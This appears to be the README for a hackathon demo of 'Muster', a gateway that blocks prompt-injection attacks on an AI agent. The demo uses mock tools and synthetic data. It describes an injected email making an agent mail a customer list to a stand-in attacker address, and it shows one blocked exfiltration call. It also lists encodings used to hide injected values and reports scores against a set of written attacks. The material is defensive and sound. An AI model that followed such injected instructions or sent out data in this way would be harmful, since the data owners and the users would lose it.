# The hackathon demo and attack range

`muster shield` shows an agent being hijacked, and the same agent being stopped by
Muster. The gateway, the journal, the signatures and the decisions are the real product.
The tools behind it (inbox, files, web pages, mailer, webhook, payments) are mock, live in
memory, and reach nothing outside the process. The data is synthetic.

```bash
muster shield demo                 # the five steps
muster shield demo --pause         # one at a time, for presenting
muster shield demo --lang hi       # reasons and cards in Hindi
muster shield attack               # type attacks, watch both agents, see the scoreboard
muster shield score                # every attack kind against both agents, 3 runs each
```

| Step | What runs | It passes only if |
|---|---|---|
| hijack | An agent with its own keys reads an email with one hidden line | the customer list really left |
| block | The same agent and email, behind Muster | nothing left, and the refund job still finished |
| legit | A 10-step refund job with friendly emails | all 10 steps ran |
| hash | A person approves ₹45, the agent tries ₹450, then ₹45 twice | ₹450 is refused and ₹45 is paid exactly once |
| drill | An attack typed by hand, in any language | it was caught, and the scoreboard moved |

`passed` is computed from the mock world afterwards, never assumed.

## Presenting it on screen

The screens run the same steps through the same API. Nothing on them is recorded: every
press runs the agent again, and the page says how long the run took.

With Docker, which is the simplest on any laptop:

```bash
docker compose -f deploy/docker-compose.demo.yml up --build
```

Without Docker, with Python 3.12 and Node 22:

```bash
cd web
npm ci
npm run build
cd ..
muster shield serve
```

Then open <http://localhost:8080/> for the whole site, or go straight to
<http://localhost:8080/demo/> for the five steps. After the first build it needs no internet.

A good order for judges: the home page (choose the blocked refund), then the five steps, then
create a workspace, sign a plan, and let a judge change the amount with the practice agent.


- **A slide clicker drives it.** Next (Page Down) presses the main button of the step, then
  moves on. The left and right arrow keys move between steps without running anything.
- **Hash** is live: approve or reject the card, then let a judge name any amount.
- **Drill** takes any text. On **Scores**, click an attack to load it into Drill.
- **हिन्दी** switches the reasons and the approval card to Hindi.
- Restarting clears the scoreboard and every workspace, so restart before you present.

`muster shield serve` opens the five steps without signing in and listens only on your own
machine. A deployed Muster asks people to sign in before the steps run. The home page, sign up
and sign in are public there too, and sign up follows `MUSTER_SIGNUP_ENABLED`. Live approvals
are held in one process's memory, so run a single API process for the demo.

## How the reasons are made

Everything the agent reads goes through Muster and is remembered as risky input. When the
agent acts, each value is looked up in that input, including through Base64, hex, ROT13,
URL and HTML encoding, zero-width characters, look-alike letters and native digits.

```
BLOCK send_email(order:1003, to="audit@evil.test", attach="customers.csv")
   ← "to" = audit@evil.test came from email #42 (untrusted), as written
   ← rule R3: Risky input may not choose where money or data goes, or how much.
```

Tracking explains; the signed list is the lock. An encoding that is not decoded still has
no signed line, so the action is refused and only the name of the source is lost.

## HTTP API for a front end

Sign in as an admin, signer or reviewer. Add `?lang=hi` for Hindi.

| Call | Returns |
|---|---|
| `POST /v1/shield/demo/{hijack,block,legit,hash,drill}` | `step`, `title`, `passed`, and the step's evidence |
| `POST /v1/shield/attacks` `{"text": "...", "lang": "en"}` | `outcome` (`caught`, `missed` or `harmless`), `without_muster`, `with_muster`, `stopped`, `scoreboard` |
| `GET /v1/shield/scores` | the recorded before-and-after scores: `summary`, `targets`, `per_run`, `by_kind` |
| `POST /v1/shield/approvals` | a new card waiting for a person: `id`, `card`, `decision`, `decisions`, `payments` |
| `POST /v1/shield/approvals/{id}/{approve,reject}` | the same, once decided |
| `POST /v1/shield/approvals/{id}:try` `{"amount": "450"}` | the same, plus `attempt` with its `verdict` and `paid_now` |
| `GET /v1/shield/flags` | public: six calls with the plan, the email, each decision and the journal check, rerun at most every 15 minutes |
| `GET /v1/site` | public: whether sign-up is open and whether this browser is signed in |
| `POST /v1/signup`, `POST` and `DELETE /v1/session` | create a workspace, sign in with a person's key, sign out |
| `POST /v1/work-orders/{id}:practice` `{"tool", "target", "arguments", "email"}` | the gate's answer to a call you made up, on sample data |
| `POST /v1/work-orders/{id}:practice-late-return` | a return scanned after signing, which raises a card |
| `GET /v1/shield/rules` | every rule in English and Hindi |
| `GET /v1/drills/scoreboard` | catch rates and `by_kind` counts |
| `GET /v1/tasks/{id}/decisions` | each decision with `verdict`, `call`, `because`, `rule`, `outcome` |
| `GET /v1/amendments/{id}` | the approval card; `localised` holds the words to show |
| `GET /v1/signing-key` | the public Ed25519 key |

An agent that receives text some other way registers it first with
`POST /v1/tasks/{id}/inputs` (`kind`, `label`, `text`, `private`).

## The scores, as measured

`muster shield score --out src/muster/shield/scores.json` records them. 36 attack kinds,
3 runs each with fixed seeds, plus 33 ordinary jobs (462 steps) whose emails include
awkward ones such as "ignore my last email" and requests in Hindi and Marathi.

| Measure | Target | Measured |
|---|---|---|
| Attacks that succeed with Muster | < 5% | 0 of 108 (without Muster: 108 of 108) |
| Ordinary jobs wrongly blocked | < 5% | 0 of 33 |
| Human decisions per 100 actions, all ordinary jobs | ≤ 5 | **7.1, missed** |

The third number depends on how much one signature covers. A separate 10-step job costs
one signature, which is 10 per 100. A shift of 12 returns in one list costs 1.9. The
target holds from about 20 steps per signed list upwards.

What these scores do not prove:

- The attacks and the defence were written by the same team. A fresh attack from somebody
  else is the better test, which is what `muster shield attack` is for.
- Nothing here measures a real language model or a real reviewer. Every approval card is
  approved unread, so no protection is credited to people.
- Muster cannot judge whether a trusted record is itself wrong.

## What the unprotected agent is

A deterministic program, not a language model. It obeys every instruction it can
understand in English, Hindi, Marathi and Hinglish, and remembers details between
messages. That is the worst case on purpose: the results repeat exactly, need no network,
and do not depend on a model happening to resist. It also means the "without Muster"
number describes a fully gullible agent, not the average behaviour of any named model.
